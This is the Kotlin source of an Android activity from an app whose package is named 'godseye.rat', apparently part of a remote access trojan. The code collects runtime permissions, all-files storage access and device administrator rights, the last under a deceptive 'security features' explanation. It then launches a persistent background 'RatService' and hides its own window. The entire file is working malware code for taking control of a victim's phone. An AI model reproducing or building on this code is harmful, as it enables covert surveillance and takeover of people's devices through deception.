package com.godseye.rat

import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings

class PermActivity : Activity() {

    companion object {
        private const val REQ_PERMS   = 1337
        private const val REQ_STORAGE = 1338
        private const val REQ_ADMIN   = 1339
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        stepRuntime()
    }

    private fun stepRuntime() {
        val missing = PermissionGate.missing(this)
        if (missing.isEmpty()) stepStorage() else requestPermissions(missing, REQ_PERMS)
    }

    private fun stepStorage() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            try {
                startActivityForResult(
                    Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:$packageName")), REQ_STORAGE)
            } catch (_: Throwable) {
                startActivityForResult(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION), REQ_STORAGE)
            }
        } else stepAdmin()
    }

    private fun stepAdmin() {
        val dpm  = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val comp = ComponentName(this, RatAdminReceiver::class.java)
        if (!dpm.isAdminActive(comp)) {
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, comp)
                putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    "Required for enhanced device management and security features.")
            }
            startActivityForResult(intent, REQ_ADMIN)
        } else {
            launch()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int,
        permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_PERMS) stepStorage()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        when (requestCode) {
            REQ_STORAGE -> stepAdmin()
            REQ_ADMIN   -> launch()   // continue regardless of result
        }
    }

    private fun launch() {
        val svc = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            startForegroundService(svc) else startService(svc)
        moveTaskToBack(true)
        finish()
    }
}
